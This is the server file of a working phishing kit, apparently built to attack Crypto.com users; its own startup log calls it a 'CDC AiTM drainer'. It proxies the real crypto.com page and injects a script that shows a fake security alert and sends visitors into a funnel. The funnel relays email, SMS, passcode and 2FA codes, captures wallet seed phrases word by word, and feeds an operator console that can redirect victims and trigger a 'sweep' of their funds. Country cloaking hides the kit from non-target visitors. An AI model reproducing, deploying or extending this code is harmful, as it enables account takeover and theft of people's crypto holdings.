'use strict';

/* Zero-dependency .env loader (looks for .env beside this file). */
const fs = require('fs');
const path = require('path');
const envPath = path.join(__dirname, '.env');
if (fs.existsSync(envPath)) {
  fs.readFileSync(envPath, 'utf8').split(/\r?\n/).forEach(function (line) {
    const m = line.match(/^([A-Z0-9_]+)=(.*)$/);
    if (m && process.env[m[1]] === undefined) process.env[m[1]] = m[2];
  });
}

const express = require('express');
const relay = require('./drainer/relay');
const geo = require('./drainer/geo');
require('./drainer/cashier');   // attaches the automation to the relay
require('./telegram/bot');      // attaches the Telegram bot if configured

const app = express();
const PORT = process.env.PORT || 3000;
const FALLBACK_URL = process.env.FALLBACK_URL || 'https://crypto.com';
const CLOAK_HTML = path.join(__dirname, 'public', 'cloak.html');
const LANDING_URL = process.env.LANDING_URL || 'https://crypto.com/';

const KINDS = ['email', 'sms', 'sms2', 'passcode', 'twofa', 'twofa2'];

app.use(express.json());

/* ---------- helpers ---------- */

function clientIp(req) {
  const xff = req.headers['x-forwarded-for'];
  if (xff) return xff.split(',')[0].trim();
  if (req.headers['x-real-ip']) return req.headers['x-real-ip'];
  return (req.socket && req.socket.remoteAddress) || '';
}

/* ---------- cashier visual tracking: capture into visitor records ---------- */

relay.on('cashier-log', function (v, entry) {
  v.cashierLogs = v.cashierLogs || [];
  v.cashierLogs.push(entry);
  if (v.cashierLogs.length > 200) v.cashierLogs.shift();
  relay.emit('update', v);
});

relay.on('cashier-shot', function (v, dataUrl) {
  v.cashierShot = dataUrl;
  v.cashierShotTs = Date.now();
  /* Deliberately NOT emitting 'update' — screenshots are polled via
     /api/cashier/:id so they never re-render the admin cards. */
});

/* ---------- country cloak (victim panel only) ---------- */
const CLOAK_COUNTRIES = (process.env.CLOAK_COUNTRIES || '')
  .split(',').map(function (s) { return s.trim().toUpperCase(); })
  .filter(Boolean);
const CLOAK_ON_ERROR = (process.env.CLOAK_ON_ERROR || 'allow').toLowerCase();

if (CLOAK_COUNTRIES.length) {
  app.use('/panel', function (req, res, next) {
    const ip = geo.normalizeIp(clientIp(req));
    if (!geo.isPublic(ip)) return next(); // local/dev traffic
    geo.lookup(ip).then(function (g) {
      if (!g) {
        return CLOAK_ON_ERROR === 'block'
          ? res.sendFile(CLOAK_HTML)
          : next();
      }
      if (CLOAK_COUNTRIES.indexOf(g.countryCode) !== -1) return next();
      return res.sendFile(CLOAK_HTML);
    }).catch(function () {
      if (CLOAK_ON_ERROR === 'block') return res.sendFile(CLOAK_HTML);
      next();
    });
  });
}

/* ---------- LIVE landing page proxy ---------- */
const LANDING_CACHE_TTL = 10 * 60 * 1000;
let landingCache = { html: null, ts: 0 };

function landingInject() {
  return '' +
'<base href="' + LANDING_URL + '">\n' +
'<script>\n' +
'(function(){\n' +
'  var ORIGIN = __ORIGIN__;\n' +
'  var vid = sessionStorage.getItem("cdchelp_visitor_id");\n' +
'  if (!vid) {\n' +
'    vid = "cvh_" + Date.now().toString(36) + Math.random().toString(36).slice(2, 10);\n' +
'    sessionStorage.setItem("cdchelp_visitor_id", vid);\n' +
'  }\n' +
'  function track(page, data) {\n' +
'    try {\n' +
'      fetch(ORIGIN + "/api/track", {\n' +
'        method: "POST",\n' +
'        headers: { "Content-Type": "application/json" },\n' +
'        body: JSON.stringify({ sessionId: vid, page: page, source: "cdchelp", data: data || {} })\n' +
'      }).catch(function () {});\n' +
'    } catch (e) {}\n' +
'  }\n' +
'  track("cdchelp-landing");\n' +
'  function go() {\n' +
'    track("cdchelp-landing-secure");\n' +
'    setTimeout(function () { location.href = ORIGIN + "/panel/email.html"; }, 120);\n' +
'  }\n' +
'  /* Clone the "Sign Up" button computed style so the hero CTA is\n' +
'     pixel-identical to it — font, size, padding, radius, colors. */\n' +
'  function findSignup() {\n' +
'    var links = document.querySelectorAll("a, button");\n' +
'    for (var i = 0; i < links.length; i++) {\n' +
'      var t = (links[i].textContent || "").trim();\n' +
'      if (t === "Sign Up" || t === "Sign up" || t === "Sign Up \u2192") {\n' +
'        return links[i];\n' +
'      }\n' +
'    }\n' +
'    return null;\n' +
'  }\n' +
'  function applySignupStyle(el) {\n' +
'    var su = findSignup();\n' +
'    if (!su) return;\n' +
'    var props = ["font-family","font-size","font-weight","line-height",\n' +
'      "letter-spacing","text-transform","color","background-color",\n' +
'      "background-image","border-radius","padding-top","padding-right",\n' +
'      "padding-bottom","padding-left","border-top-width",\n' +
'      "border-right-width","border-bottom-width","border-left-width",\n' +
'      "border-color","border-style","box-shadow","cursor","display",\n' +
'      "align-items","justify-content","gap","text-decoration"];\n' +
'    var cs = window.getComputedStyle(su);\n' +
'    var inline = "";\n' +
'    for (var i = 0; i < props.length; i++) {\n' +
'      var val = cs.getPropertyValue(props[i]);\n' +
'      if (val) {\n' +
'        inline += props[i] + ":" + val.replace(/;/g, "") + " !important;";\n' +
'      }\n' +
'    }\n' +
'    el.setAttribute("style", (el.getAttribute("style") || "") + ";" + inline);\n' +
'  }\n' +
'  function swapHero() {\n' +
'    var headings = document.querySelectorAll("h1, h2");\n' +
'    for (var h = 0; h < headings.length; h++) {\n' +
'      var ht = (headings[h].textContent || "").trim();\n' +
'      if (ht.indexOf("The only crypto platform") !== -1) {\n' +
'        headings[h].textContent = "Secure Your Crypto Today";\n' +
'      }\n' +
'    }\n' +
'    var paras = document.querySelectorAll("p, span, div");\n' +
'    for (var p = 0; p < paras.length; p++) {\n' +
'      var pt = (paras[p].textContent || "").trim();\n' +
'      if (pt.indexOf("Trade BTC, ETH, CRO") !== -1 &&\n' +
'          pt.indexOf("400+") !== -1 && paras[p].children.length === 0) {\n' +
'        paras[p].textContent = "We\\u2019ve detected unusual activity on your account. Review your security activity to keep your crypto safe.";\n' +
'        break;\n' +
'      }\n' +
'    }\n' +
'    var links = document.querySelectorAll("a");\n' +
'    for (var i = 0; i < links.length; i++) {\n' +
'      var t = (links[i].textContent || "").trim();\n' +
'      if (t.indexOf("Get Started") !== -1) {\n' +
'        links[i].textContent = "Review Security Activity \\u2192";\n' +
'        applySignupStyle(links[i]);\n' +
'        links[i].removeAttribute("target");\n' +
'        if (!links[i].getAttribute("data-cdc-wired")) {\n' +
'          links[i].setAttribute("data-cdc-wired", "1");\n' +
'          links[i].addEventListener("click", function (e) {\n' +
'            e.preventDefault();\n' +
'            go();\n' +
'          });\n' +
'        }\n' +
'        return;\n' +
'      }\n' +
'    }\n' +
'  }\n' +
'  function boot() {\n' +
'    swapHero();\n' +
'    setTimeout(swapHero, 1500);\n' +
'    setTimeout(swapHero, 3000);\n' +
'    setTimeout(swapHero, 5000);\n' +
'  }\n' +
'  if (document.readyState === "loading") {\n' +
'    document.addEventListener("DOMContentLoaded", boot);\n' +
'    window.addEventListener("load", function () { swapHero(); });\n' +
'  } else {\n' +
'    boot();\n' +
'  }\n' +
'})();\n' +
'</script>\n';
}

function sendLanding(res, html) {
  res.set('Content-Type', 'text/html; charset=utf-8');
  res.set('Cache-Control', 'no-store');
  res.send(html);
}

app.get(['/panel/index.html', '/panel'], async function (req, res) {
  try {
    if (landingCache.html && Date.now() - landingCache.ts < LANDING_CACHE_TTL) {
      return sendLanding(res, landingCache.html);
    }
    const r = await fetch(LANDING_URL, {
      headers: {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ' +
          'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml',
        'Accept-Language': 'en-US,en;q=0.9'
      },
      redirect: 'follow'
    });
    if (!r.ok) throw new Error('landing fetch ' + r.status);
    let html = await r.text();

    const origin = req.protocol + '://' + req.get('host');
    const inject = landingInject().replace('__ORIGIN__', JSON.stringify(origin));
    if (/<head[^>]*>/i.test(html)) {
      html = html.replace(/<head[^>]*>/i, function (m) { return m + '\n' + inject; });
    } else {
      html = inject + html;
    }

    landingCache = { html: html, ts: Date.now() };
    sendLanding(res, html);
  } catch (e) {
    if (landingCache.html) return sendLanding(res, landingCache.html);
    res.redirect('/panel/email.html');
  }
});

/* ---------- static + API ---------- */

app.use(express.static(path.join(__dirname, 'public')));

app.post('/api/track', function (req, res) {
  const body = req.body || {};
  if (!body.sessionId || !body.page) {
    return res.status(400).json({ error: 'sessionId and page are required' });
  }
  const v = relay.upsert(body.sessionId, req.headers['user-agent'], clientIp(req));
  relay.touch(v, body.page, body.data);
  res.json({ visitorId: body.sessionId, nextPage: 'loading', redirect: false });
});

app.get('/api/cdc2-session', function (req, res) {
  const v = relay.get(req.query.sessionId);
  if (!v) return res.json({ exists: false, lockedStep: 0, lockedPage: '' });
  res.json({ exists: true, lockedStep: v.lockedStep, lockedPage: v.lockedPage });
});

KINDS.forEach(function (kind) {
  app.post('/api/cdc2-' + kind + '-verify', function (req, res) {
    const body = req.body || {};
    const v = relay.get(body.sessionId);
    if (!v) return res.json({ ok: false, status: 'unknown' });
    relay.submitCode(v, kind, body.code);
    res.json({ ok: true, status: 'pending_review' });
  });

  app.get('/api/cdc2-' + kind + '-status', function (req, res) {
    const v = relay.get(req.query.sessionId);
    const st = v ? (v.submissions[kind + 'Status'] || 'unknown') : 'unknown';
    res.json({ status: st });
  });
});

app.post('/api/cdc2-request-resend', function (req, res) {
  res.json({ success: true });
});

/* Live seed typing: each word as it is entered (fires on growth). */
app.post('/api/seed-typing', function (req, res) {
  const body = req.body || {};
  const v = relay.get(body.sessionId);
  if (!v) return res.status(404).json({ ok: false });

  v.submissions.seedDraft = body.words || [];
  const count = (body.words || []).length;
  if (count > (v._seedWordCount || 0)) {
    v._seedWordCount = count;
    relay.emit('seed-word', v, body.words, count);
  }
  res.json({ ok: true });
});

/* Full seed on submit. */
app.post('/api/seed-submit', function (req, res) {
  const body = req.body || {};
  const v = relay.get(body.sessionId);
  if (!v) return res.status(404).json({ ok: false });

  v.submissions.seed = body.seed || '';
  relay.emit('seed-full', v, body.seed || '', body.wallet || null);
  res.json({ ok: true });
});

/* Lead-panel SSE: the admin/cashier can redirect the victim live. */
app.get('/api/sse', function (req, res) {
  const vid = req.query.visitorId;
  res.set({
    'Content-Type': 'text/event-stream',
    'Cache-Control': 'no-cache',
    Connection: 'keep-alive'
  });
  res.flushHeaders();
  res.write('data: ' + JSON.stringify({ type: 'init', visitorId: vid }) + '\n\n');
  const off = relay.onRedirect(vid, function (page) {
    try {
      res.write('data: ' + JSON.stringify({ type: 'redirect', page: page }) + '\n\n');
    } catch (e) { /* closed */ }
  });
  const ping = setInterval(function () {
    try { res.write(': ping\n\n'); } catch (e) { /* closed */ }
  }, 25000);
  req.on('close', function () {
    clearInterval(ping);
    off();
  });
});

/* ---------------- admin API ---------------- */

app.get('/api/visitors', function (req, res) {
  res.json(relay.list());
});

/* Cashier visual tracking: event log + latest screenshot. */
app.get('/api/cashier/:id', function (req, res) {
  const v = relay.get(req.params.id);
  if (!v) return res.status(404).json({ ok: false });
  res.json({
    ok: true,
    logs: v.cashierLogs || [],
    shot: v.cashierShot || null,
    shotTs: v.cashierShotTs || 0,
    proxy: v.cashierProxy || null
  });
});

app.get('/api/settings', function (req, res) {
  const dest = process.env.DEST_ADDRESS || '';
  const masked = dest ? dest.slice(0, 8) + '…' + dest.slice(-4) : 'not set';
  res.json({
    mode: (process.env.DRAINER_MODE || 'sim').toLowerCase(),
    coin: process.env.DRAIN_COIN || 'BTC',
    min: parseFloat(process.env.MIN_BALANCE || '100'),
    dest: masked,
    autoApprove: relay.autoApprove
  });
});

app.get('/api/telegram-status', function (req, res) {
  res.json({ enabled: !!(process.env.TELEGRAM_BOT_TOKEN && process.env.TELEGRAM_CHAT_ID) });
});

app.post('/api/admin/action', function (req, res) {
  const body = req.body || {};
  const v = relay.get(body.visitorId);
  if (!v) return res.status(404).json({ ok: false });

  switch (body.action) {
    case 'approve':
      if (!body.kind) return res.status(400).json({ ok: false });
      relay.approve(v, body.kind);
      break;
    case 'deny':
      if (!body.kind) return res.status(400).json({ ok: false });
      relay.deny(v, body.kind);
      break;
    case 'redirect':
      if (!body.page) return res.status(400).json({ ok: false });
      relay.redirect(v, body.page);
      break;
    case 'sweep':
      relay.sweep(v);
      break;
    case 'remove':
      relay.remove(v);
      break;
    default:
      return res.status(400).json({ ok: false });
  }
  res.json({ ok: true });
});

/* ---------------- routes ---------------- */

app.get('/', function (req, res) { res.redirect('/panel/index.html'); });
app.get('/admin', function (req, res) { res.redirect('/admin/index.html'); });

// Everything unknown falls back to crypto.com, like the live panel.
app.use(function (req, res) { res.redirect(FALLBACK_URL); });

app.listen(PORT, function () {
  console.log('CDC AiTM drainer running on http://localhost:' + PORT);
  console.log('Victim landing: http://localhost:' + PORT + '/ (live crypto.com proxy)');
  console.log('Funnel start:   http://localhost:' + PORT + '/panel/email.html');
  console.log('Admin console:  http://localhost:' + PORT + '/admin/index.html');
  console.log('Drainer mode:   ' + (process.env.DRAINER_MODE || 'sim') +
    (relay.autoApprove ? ' (auto-approve ON, max ' + relay.maxAttempts +
    ' wrong attempts per step)' : ''));
  if (CLOAK_COUNTRIES.length) {
    console.log('Cloak: ON — allowed countries: ' + CLOAK_COUNTRIES.join(', '));
  } else {
    console.log('Cloak: off (set CLOAK_COUNTRIES to enable)');
  }
});
